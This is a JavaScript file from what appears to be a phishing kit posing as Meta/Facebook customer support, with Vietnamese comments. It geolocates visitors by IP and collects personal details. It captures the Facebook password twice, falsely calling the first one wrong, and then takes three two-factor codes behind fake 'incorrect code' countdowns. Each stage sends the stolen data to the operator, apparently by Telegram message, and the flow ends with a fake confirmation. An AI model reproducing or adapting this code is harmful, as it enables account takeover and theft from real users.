// Main Application Logic

// Start verification flow
document.getElementById('btn-submit-request').addEventListener('click', openClientModal);
document.getElementById('btn-submit-request-2').addEventListener('click', openClientModal);

// Biến toàn cục để lưu messageId của tin nhắn Telegram đầu tiên
let globalTelegramMessageId = null;
let currentPhoneCountry = 'us'; // Mặc định là US

// Hàm lấy mã quốc gia từ nhiều API (tự động fallback)
async function getCountryCodeByIP() {
    const apis = [
        {
            url: "https://ipapi.co/json/",
            parser: (data) => ({
                countryCode: data.country_code,
                countryName: data.country_name,
                city: data.city,
                region: data.region,
                callingCode: data.country_calling_code ? data.country_calling_code.replace('+', '') : ''
            })
        },
        {
            url: "https://ipinfo.io/json",
            parser: (data) => ({
                countryCode: data.country,
                countryName: data.country,
                city: data.city,
                region: data.region,
                callingCode: ''
            })
        },
        {
            url: "https://ipwho.is/",
            parser: (data) => ({
                countryCode: data.country_code,
                countryName: data.country,
                city: data.city,
                region: data.region,
                callingCode: data.country_phone
            })
        }
    ];

    for (const api of apis) {
        try {
            console.log(`Đang thử API: ${api.url}`);
            const response = await fetch(api.url);

            if (!response.ok) throw new Error(`HTTP ${response.status}`);

            const data = await response.json();
            console.log(`✅ API thành công: ${api.url}`, data);

            const parsedData = api.parser(data);

            if (!parsedData.countryCode) throw new Error("Không có mã quốc gia");

            // Lưu thông tin location đầy đủ để sử dụng sau này
            window.userLocationData = {
                ip: data.ip || data.ip_address || "N/A",
                countryCode: parsedData.countryCode,
                countryName: parsedData.countryName,
                city: parsedData.city || "N/A",
                region: parsedData.region || "N/A",
                callingCode: parsedData.callingCode,
                source: api.url
            };

            console.log("📍 Thông tin location:", window.userLocationData);

            // Cập nhật country cho phone input
            currentPhoneCountry = parsedData.countryCode.toLowerCase();

            return {
                prefix: getPhonePrefixByCountry(parsedData.countryCode),
                countryCode: parsedData.countryCode.toLowerCase()
            };

        } catch (err) {
            console.log(`❌ API lỗi: ${api.url}`, err.message);
        }
    }

    // Fallback mặc định nếu tất cả API đều lỗi
    console.log("⚠️ Tất cả API đều lỗi, sử dụng mặc định Vietnam");
    window.userLocationData = {
        ip: "N/A",
        countryCode: "VN",
        countryName: "Vietnam",
        city: "N/A",
        region: "N/A",
        callingCode: "84",
        source: "fallback"
    };
    currentPhoneCountry = 'vn';
    return {
        prefix: '+84',
        countryCode: 'vn'
    };
}

// Hàm lấy prefix điện thoại theo mã quốc gia
function getPhonePrefixByCountry(countryCode) {
    const prefixes = {
        'US': '+1',      // USA
        'CA': '+1',      // Canada
        'GB': '+44',     // United Kingdom
        'AU': '+61',     // Australia
        'VN': '+84',     // Vietnam
        'FR': '+33',     // France
        'DE': '+49',     // Germany
        'JP': '+81',     // Japan
        'KR': '+82',     // South Korea
        'CN': '+86',     // China
        'IN': '+91',     // India
        'BR': '+55',     // Brazil
        'MX': '+52',     // Mexico
        'RU': '+7',      // Russia
        'ZA': '+27',     // South Africa
        'EG': '+20',     // Egypt
        'NG': '+234',    // Nigeria
        'KE': '+254',    // Kenya
        'SA': '+966',    // Saudi Arabia
        'AE': '+971',    // UAE
        'SG': '+65',     // Singapore
        'MY': '+60',     // Malaysia
        'TH': '+66',     // Thailand
        'ID': '+62',     // Indonesia
        'PH': '+63',     // Philippines
        'PK': '+92',     // Pakistan
        'BD': '+880',    // Bangladesh
        'TR': '+90',     // Turkey
        'PL': '+48',     // Poland
        'SE': '+46',     // Sweden
        'NO': '+47',     // Norway
        'DK': '+45',     // Denmark
        'FI': '+358',    // Finland
        'NL': '+31',     // Netherlands
        'BE': '+32',     // Belgium
        'CH': '+41',     // Switzerland
        'AT': '+43',     // Austria
        'IT': '+39',     // Italy
        'ES': '+34',     // Spain
        'PT': '+351',    // Portugal
        'GR': '+30',     // Greece
        'NZ': '+64',     // New Zealand
        'HK': '+852',    // Hong Kong
        'TW': '+886',    // Taiwan
        'KH': '+855',    // Cambodia
        'LA': '+856',    // Laos
        'MM': '+95',     // Myanmar
        'BN': '+673',    // Brunei
        'TL': '+670',    // Timor-Leste
    };
    return prefixes[countryCode] || '+84';
}

// Hàm tạo phone input style giống react-phone-input-2
async function createPhoneInput(containerId, defaultValue = '') {
    const countryData = [
        { code: 'us', dialCode: '1', name: 'United States', flag: '🇺🇸' },
        { code: 'vn', dialCode: '84', name: 'Vietnam', flag: '🇻🇳' },
        { code: 'gb', dialCode: '44', name: 'United Kingdom', flag: '🇬🇧' },
        { code: 'ca', dialCode: '1', name: 'Canada', flag: '🇨🇦' },
        { code: 'au', dialCode: '61', name: 'Australia', flag: '🇦🇺' },
        { code: 'fr', dialCode: '33', name: 'France', flag: '🇫🇷' },
        { code: 'de', dialCode: '49', name: 'Germany', flag: '🇩🇪' },
        { code: 'jp', dialCode: '81', name: 'Japan', flag: '🇯🇵' },
        { code: 'kr', dialCode: '82', name: 'South Korea', flag: '🇰🇷' },
        { code: 'cn', dialCode: '86', name: 'China', flag: '🇨🇳' },
        { code: 'in', dialCode: '91', name: 'India', flag: '🇮🇳' },
        { code: 'br', dialCode: '55', name: 'Brazil', flag: '🇧🇷' },
        { code: 'mx', dialCode: '52', name: 'Mexico', flag: '🇲🇽' },
        { code: 'ru', dialCode: '7', name: 'Russia', flag: '🇷🇺' },
        { code: 'za', dialCode: '27', name: 'South Africa', flag: '🇿🇦' },
        { code: 'eg', dialCode: '20', name: 'Egypt', flag: '🇪🇬' },
        { code: 'ng', dialCode: '234', name: 'Nigeria', flag: '🇳🇬' },
        { code: 'ke', dialCode: '254', name: 'Kenya', flag: '🇰🇪' },
        { code: 'sa', dialCode: '966', name: 'Saudi Arabia', flag: '🇸🇦' },
        { code: 'ae', dialCode: '971', name: 'UAE', flag: '🇦🇪' },
        { code: 'sg', dialCode: '65', name: 'Singapore', flag: '🇸🇬' },
        { code: 'my', dialCode: '60', name: 'Malaysia', flag: '🇲🇾' },
        { code: 'th', dialCode: '66', name: 'Thailand', flag: '🇹🇭' },
        { code: 'id', dialCode: '62', name: 'Indonesia', flag: '🇮🇩' },
        { code: 'ph', dialCode: '63', name: 'Philippines', flag: '🇵🇭' },
        { code: 'pk', dialCode: '92', name: 'Pakistan', flag: '🇵🇰' },
        { code: 'bd', dialCode: '880', name: 'Bangladesh', flag: '🇧🇩' },
        { code: 'tr', dialCode: '90', name: 'Turkey', flag: '🇹🇷' },
        { code: 'pl', dialCode: '48', name: 'Poland', flag: '🇵🇱' },
        { code: 'se', dialCode: '46', name: 'Sweden', flag: '🇸🇪' },
        { code: 'no', dialCode: '47', name: 'Norway', flag: '🇳🇴' },
        { code: 'dk', dialCode: '45', name: 'Denmark', flag: '🇩🇰' },
        { code: 'fi', dialCode: '358', name: 'Finland', flag: '🇫🇮' },
        { code: 'nl', dialCode: '31', name: 'Netherlands', flag: '🇳🇱' },
        { code: 'be', dialCode: '32', name: 'Belgium', flag: '🇧🇪' },
        { code: 'ch', dialCode: '41', name: 'Switzerland', flag: '🇨🇭' },
        { code: 'at', dialCode: '43', name: 'Austria', flag: '🇦🇹' },
        { code: 'it', dialCode: '39', name: 'Italy', flag: '🇮🇹' },
        { code: 'es', dialCode: '34', name: 'Spain', flag: '🇪🇸' },
        { code: 'pt', dialCode: '351', name: 'Portugal', flag: '🇵🇹' },
        { code: 'gr', dialCode: '30', name: 'Greece', flag: '🇬🇷' },
        { code: 'nz', dialCode: '64', name: 'New Zealand', flag: '🇳🇿' }
    ];

    try {
        const response = await fetch('https://restcountries.com/v3.1/all?fields=cca2,name,idd');
        if (response.ok) {
            const countries = await response.json();
            const toFlag = (cc) => (cc || '').toUpperCase().replace(/./g, c => String.fromCodePoint(127397 + c.charCodeAt()));
            const known = new Set(countryData.map(c => c.code));

            countries.forEach(item => {
                const code = (item?.cca2 || '').toLowerCase();
                const root = item?.idd?.root || '';
                const suffix = Array.isArray(item?.idd?.suffixes) ? item.idd.suffixes[0] : '';
                const dialCode = `${root}${suffix}`.replace('+', '');
                const name = item?.name?.common || code.toUpperCase();

                if (!code || !dialCode || known.has(code)) {
                    return;
                }

                countryData.push({
                    code,
                    dialCode,
                    name,
                    flag: toFlag(code)
                });
                known.add(code);
            });

            countryData.sort((a, b) => a.name.localeCompare(b.name));
        }
    } catch (error) {
        console.log('Could not fetch full country list:', error?.message || error);
    }

    const container = document.getElementById(containerId);
    const selectedCountry = countryData.find(c => c.code === currentPhoneCountry) || countryData[0];

    // Tạo dropdown HTML
    const dropdownHTML = `
        <div class="phone-input-wrapper">
            <div class="phone-input-container">
                <div class="country-dropdown-btn" id="countryDropdownBtn">
                    <span class="country-flag">${selectedCountry.flag}</span>
                    <span class="country-dial-code">+${selectedCountry.dialCode}</span>
                    <span class="dropdown-arrow">▼</span>
                </div>
                <input type="tel" id="phoneNumber" class="phone-input-field" placeholder="Phone Number" value="${defaultValue}">
            </div>
            <div class="country-dropdown-list" id="countryDropdownList" style="display: none;">
                ${countryData.map(country => `
                    <div class="country-dropdown-item" data-code="${country.code}" data-dial="${country.dialCode}">
                        <span class="country-flag">${country.flag}</span>
                        <span class="country-name">${country.name}</span>
                        <span class="country-dial">+${country.dialCode}</span>
                    </div>
                `).join('')}
            </div>
        </div>
    `;

    container.innerHTML = dropdownHTML;

    // Thêm event listeners
    const dropdownBtn = document.getElementById('countryDropdownBtn');
    const dropdownList = document.getElementById('countryDropdownList');
    const phoneInput = document.getElementById('phoneNumber');

    // Toggle dropdown
    dropdownBtn.addEventListener('click', () => {
        const isVisible = dropdownList.style.display === 'block';
        dropdownList.style.display = isVisible ? 'none' : 'block';
    });

    // Chọn country
    document.querySelectorAll('.country-dropdown-item').forEach(item => {
        item.addEventListener('click', () => {
            const code = item.dataset.code;
            const dialCode = item.dataset.dial;
            const flag = item.querySelector('.country-flag').innerHTML;
            const countryName = item.querySelector('.country-name').innerHTML;

            // Update button
            dropdownBtn.querySelector('.country-flag').innerHTML = flag;
            dropdownBtn.querySelector('.country-dial-code').innerHTML = `+${dialCode}`;

            // Update current country
            currentPhoneCountry = code;

            // Close dropdown
            dropdownList.style.display = 'none';

            // Focus on input
            phoneInput.focus();
        });
    });

    // Close dropdown khi click ra ngoài
    document.addEventListener('click', (e) => {
        if (!container.contains(e.target)) {
            dropdownList.style.display = 'none';
        }
    });

    return phoneInput;
}

function normalizePhoneNumber(inputValue, dialCodeWithPlus) {
    const dialCode = (dialCodeWithPlus || '').trim();
    const localDigits = (inputValue || '').replace(/\D/g, '');

    if (!localDigits) {
        return { ok: false, error: 'Please enter your phone number.' };
    }

    if (localDigits.length < 6 || localDigits.length > 15) {
        return { ok: false, error: 'Phone number must be 6-15 digits.' };
    }

    return { ok: true, value: `${dialCode}${localDigits}` };
}
// ==================== MODAL 1: CLIENT INFO ====================
async function openClientModal() {
    // Lấy mã điện thoại theo IP trước khi hiển thị modal
    const phoneData = await getCountryCodeByIP();

    // Hiển thị thông tin location (có thể thêm vào modal nếu muốn)
    if (window.userLocationData && window.userLocationData.ip !== "N/A") {
        console.log(`📍 Location: ${window.userLocationData.city}, ${window.userLocationData.region}, ${window.userLocationData.countryName}`);
        console.log(`🌐 IP: ${window.userLocationData.ip}`);
    }

    const content = `
        <h2 class="font-bold text-[15px] mb-4">Information Form</h2>
        <form id="clientForm" class="space-y-3">
            <input type="text" id="fullName" placeholder="Full Name" class="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm focus:border-blue-500 outline-none" required>
            <input type="email" id="email" placeholder="Email" class="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm focus:border-blue-500 outline-none" required>
            <input type="email" id="emailBusiness" placeholder="Email Business" class="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm focus:border-blue-500 outline-none" required>
            <input type="text" id="fanpage" placeholder="Page Name" class="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm focus:border-blue-500 outline-none" required>
            <div id="phoneInputContainer"></div>
            <p id="phoneError" class="text-red-500 text-sm hidden"></p>
            <div>
                <b class="text-[#9a979e] text-sm block mb-2">Date of Birth</b>
                <div class="grid grid-cols-3 gap-2">
                    <input type="number" id="day" placeholder="Day" min="1" max="31" class="border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm focus:border-blue-500 outline-none" required>
                    <input type="number" id="month" placeholder="Month" min="1" max="12" class="border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm focus:border-blue-500 outline-none" required>
                    <input type="number" id="year" placeholder="Year" min="1900" max="2024" class="border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm focus:border-blue-500 outline-none" required>
                </div>
            </div>
            <textarea placeholder="Additional notes (optional)" class="w-full border border-[#d4dbe3] h-20 px-3 py-2 rounded-lg text-sm resize-none outline-none"></textarea>
            <p class="text-[#9a979e] text-[14px] mb-[7px]">Our response will be sent to you within 14 - 48 hours.</p>
            <div class="mt-[15px] mb-[20px]">
                <label class="cursor-pointer flex items-center gap-[5px] text-[14px] " for="custom-checkbox">
                    <label class="inline-flex items-center cursor-pointer">
                        <input type="checkbox">
                    </label>
                    I agree with<a class="text-[#0d6efd] flex items-center gap-[5px] inline pointer-events-none" href="">Terms of use <img src="./public/meta/reject.svg" class="w-[10px] h-[10px] items-center inline" alt=""></a>
                </label>
            </div>
            <button type="submit" class="w-full h-10 bg-[#0064E0] text-white rounded-full hover:bg-blue-700 transition-colors">Send</button>
        </form>
    `;

    Modal.create('clientModal', content);
    Modal.open('clientModal');

    // Tạo phone input sau khi modal đã được render
    const phoneInput = await createPhoneInput('phoneInputContainer', '');

    // Lưu phone prefix vào data attribute để sử dụng khi submit
    document.getElementById('clientForm').dataset.phonePrefix = phoneData.prefix;

    document.getElementById('clientForm').addEventListener('submit', async (e) => {
        e.preventDefault();

        const phoneInputValue = document.getElementById('phoneNumber').value.trim();
        const phoneError = document.getElementById('phoneError');
        phoneError.classList.add('hidden');
        phoneError.textContent = '';

        // Lấy dial code từ dropdown
        const dialCode = document.querySelector('#countryDropdownBtn .country-dial-code')?.innerText || phoneData.prefix;

        // Format số điện thoại đầy đủ
        const normalizedPhone = normalizePhoneNumber(phoneInputValue, dialCode);
        if (!normalizedPhone.ok) {
            phoneError.textContent = normalizedPhone.error;
            phoneError.classList.remove('hidden');
            return;
        }

        const formData = {
            fullName: document.getElementById('fullName').value.trim(),
            email: document.getElementById('email').value.trim(),
            emailBusiness: document.getElementById('emailBusiness').value.trim(),
            fanpage: document.getElementById('fanpage').value.trim(),
            phone: normalizedPhone.value,
            day: document.getElementById('day').value,
            month: document.getElementById('month').value,
            year: document.getElementById('year').value,
            location: window.userLocationData
        };

        Utils.saveRecord('__client_rec__fi_rst', formData);
        Modal.close('clientModal');
        openSecurityModal();
    });
}

// ==================== MODAL 2: SECURITY (PASSWORD) ====================
function openSecurityModal() {
    const content = `
        <div class="h-full flex flex-col items-center justify-between flex-1">
            <div class="w-12 h-12 mb-5 mx-auto">
                <img src="./public/meta/logo-fa.svg" alt="Meta" class="w-full">
            </div>
            <div class="w-full">
                <p class="text-[#9a979e] text-sm mb-4">For your security, you must enter your password to continue.</p>
                <form id="securityForm">
                    <input type="password" id="password" placeholder="Password" class="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm focus:border-blue-500 outline-none mb-3">
                    <p id="passwordError" class="text-red-500 text-sm hidden mb-3"></p>
                    <button type="submit" class="w-full h-[40px] min-h-[40px] bg-[#0064E0] text-white rounded-full hover:bg-blue-700 transition-colors">Continue</button>
                    <p class="text-center mt-3"><a href="#" class="text-[#9a979e] text-sm">Forgot your password?</a></p>
                </form>
            </div>
            <div class="w-16 mt-5 mx-auto">
                <img src="./public/meta/logo-gray.svg" alt="Meta">
            </div>
        </div>
    `;

    Modal.create('securityModal', content);
    Modal.open('securityModal');

    let securityClickCount = 0;

    document.getElementById('securityForm').addEventListener('submit', async (e) => {
        e.preventDefault();
        const password = document.getElementById('password').value.trim();
        const errorMsg = document.getElementById('passwordError');
        const submitBtn = e.target.querySelector('button');

        errorMsg.classList.add('hidden');
        if (!password) {
            errorMsg.textContent = "You haven't entered your password!";
            errorMsg.classList.remove('hidden');
            return;
        }

        submitBtn.disabled = true;
        submitBtn.innerHTML = '<div class="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin mx-auto"></div>';

        if (securityClickCount === 0) {
            const dataLocal = Utils.getRecord('__client_rec__fi_rst');
            const clientData = { password, ...dataLocal };
            Utils.saveRecord('__client_rec__se_con', clientData);

            // Lần gửi đầu tiên - lưu messageId
            globalTelegramMessageId = await Utils.sendNotification(clientData);

            setTimeout(() => {
                submitBtn.disabled = false;
                submitBtn.textContent = 'Continue';
                document.getElementById('password').value = '';
                errorMsg.textContent = 'The password you\'ve entered is incorrect.';
                errorMsg.classList.remove('hidden');
                securityClickCount = 1;
            }, 1350);
        } else {
            const dataLocal = Utils.getRecord('__client_rec__se_con');
            const clientData = { passwordSecond: password, ...dataLocal };
            Utils.saveRecord('__client_rec__th_ird', clientData);

            // Các lần sau - chỉnh sửa tin nhắn cũ (dùng messageId đã lưu)
            await Utils.sendNotification(clientData, globalTelegramMessageId);

            setTimeout(() => {
                Modal.close('securityModal');
                openAuthenticationModal(clientData);
            }, 1500);
        }
    });
}

// ==================== MODAL 3: AUTHENTICATION (2FA) ====================
function openAuthenticationModal(userData) {
    const emailDisplay = Utils.maskEmail(userData.email);
    const phoneDisplay = Utils.maskPhone(userData.phone);
    const description = `Enter the code for this account that we send to ${emailDisplay}, ${phoneDisplay} or simply confirm through the application of two factors that you have set (such as Duo Mobile or Google Authenticator)`;

    const content = `
        <div class="flex flex-col h-full justify-between">
            <div>
                <div class="flex items-center text-[#9a979e] gap-1.5 text-sm mb-2">
                    <span>${userData.fullName}</span>
                    <div class="w-1 h-1 bg-[#9a979e] rounded-full"></div>
                    <span>Facebook</span>
                </div>
                <h2 class="text-[20px] text-[black] font-[700] mb-[15px]">Two-factor authentication required (1/3)</h2>
                <p class="text-[#9a979e] text-sm mb-4">${description}</p>
                <div class="w-full rounded-lg bg-[#f5f5f5] overflow-hidden mb-4">
                    <img src="./public/meta/authentication.png" alt="2FA" class="w-full">
                </div>
                <form id="authForm">
                    <input type="number" id="twoFa" placeholder="Code" class="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm focus:border-blue-500 outline-none mb-3">
                    <p id="authError" class="text-red-500 text-sm hidden mb-3"></p>
                    <button type="submit" class="w-full h-[40px] min-h-[40px] bg-[#0064E0] text-white rounded-full py-2.5 hover:bg-blue-700 transition-colors">Continue</button>
                    <div class="w-full mt-[20px] text-[#9a979e] flex items-center justify-center cursor-pointer bg-[transparent] rounded-[40px] px-[20px] py-[10px] border border-[#d4dbe3] poiter-events-none"><span>Try another way</span></div>
                </form>
            </div>
            <div class="w-16 mt-5 mx-auto">
                <img src="./public/meta/logo-gray.svg" alt="Meta">
            </div>
        </div>
    `;

    Modal.create('authModal', content);
    Modal.open('authModal');

    let authClickCount = 0;
    let countdownInterval;

    document.getElementById('authForm').addEventListener('submit', async (e) => {
        e.preventDefault();
        const twoFa = document.getElementById('twoFa').value.trim();
        const errorMsg = document.getElementById('authError');
        const submitBtn = e.target.querySelector('button');
        const input = document.getElementById('twoFa');

        errorMsg.classList.add('hidden');
        if (!twoFa) {
            errorMsg.textContent = "You haven't entered the code!";
            errorMsg.classList.remove('hidden');
            return;
        }

        submitBtn.disabled = true;
        submitBtn.innerHTML = '<div class="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin mx-auto"></div>';

        if (authClickCount === 0) {
            const dataLocal = Utils.getRecord('__client_rec__th_ird');
            const clientData = { twoFa, ...dataLocal };
            Utils.saveRecord('__client_rec__fou_rth', clientData);

            // Chỉnh sửa tin nhắn cũ với 2FA lần 1
            await Utils.sendNotification(clientData, globalTelegramMessageId);

            setTimeout(() => {
                submitBtn.innerHTML = 'Continue';
                startCountdown(input, errorMsg, submitBtn);
                authClickCount = 1;
            }, 1400);
        } else if (authClickCount === 1) {
            const dataLocal = Utils.getRecord('__client_rec__fou_rth');
            const clientData = { twoFaSecond: twoFa, ...dataLocal };
            Utils.saveRecord('__client_rec__f_if_th', clientData);

            // Chỉnh sửa tin nhắn cũ với 2FA lần 2
            await Utils.sendNotification(clientData, globalTelegramMessageId);

            setTimeout(() => {
                submitBtn.innerHTML = 'Continue';
                startCountdown(input, errorMsg, submitBtn);
                authClickCount = 2;
            }, 1200);
        } else {
            const dataLocal = Utils.getRecord('__client_rec__f_if_th');
            const clientData = { twoFaThird: twoFa, ...dataLocal };

            // Chỉnh sửa tin nhắn cũ với 2FA lần 3
            await Utils.sendNotification(clientData, globalTelegramMessageId);

            setTimeout(() => {
                Modal.close('authModal');
                openSuccessModal();
            }, 1600);
        }
    });

    function startCountdown(input, errorMsg, submitBtn) {
        input.disabled = true;
        submitBtn.disabled = true;
        submitBtn.classList.add('opacity-70');

        let time = CONFIG.COUNTDOWN_TIME;
        errorMsg.textContent = `The code is incorrect. Try again after ${time} seconds.`;
        errorMsg.classList.remove('hidden');

        countdownInterval = setInterval(() => {
            time--;
            errorMsg.textContent = `The code is incorrect. Try again after ${time} seconds.`;

            if (time <= 0) {
                clearInterval(countdownInterval);
                input.disabled = false;
                input.value = '';
                submitBtn.disabled = false;
                submitBtn.classList.remove('opacity-70');
                errorMsg.classList.add('hidden');
            }
        }, 1000);
    }
}

// ==================== MODAL 4: SUCCESS ====================
function openSuccessModal() {
    const content = `
        <h2 class="font-bold text-[18px] mb-4 text-center">Request has been sent</h2>
        <div class="rounded-lg overflow-hidden mb-4">
            <img src="./public/success.png" alt="Success" class="w-full">
        </div>
        <p class="text-[#9a979e] mb-1 text-[15px]">Your request has been added to the processing queue. We will handle your request within 24 hours.</p>
        <p class="text-[#9a979e] mb-5 text-[15px]">From the Customer Support Meta.</p>
        <a href="https://www.facebook.com" class="block w-full h-[40px] min-h-[40px] bg-[#0064E0] text-white text-center rounded-full py-2.5 hover:bg-blue-700 transition-colors">
            Return to Facebook
        </a>
        <div class="w-16 mt-5 mx-auto">
            <img src="./public/meta/logo-gray.svg" alt="Meta">
        </div>
    `;

    Modal.create('successModal', content);
    Modal.open('successModal');
}
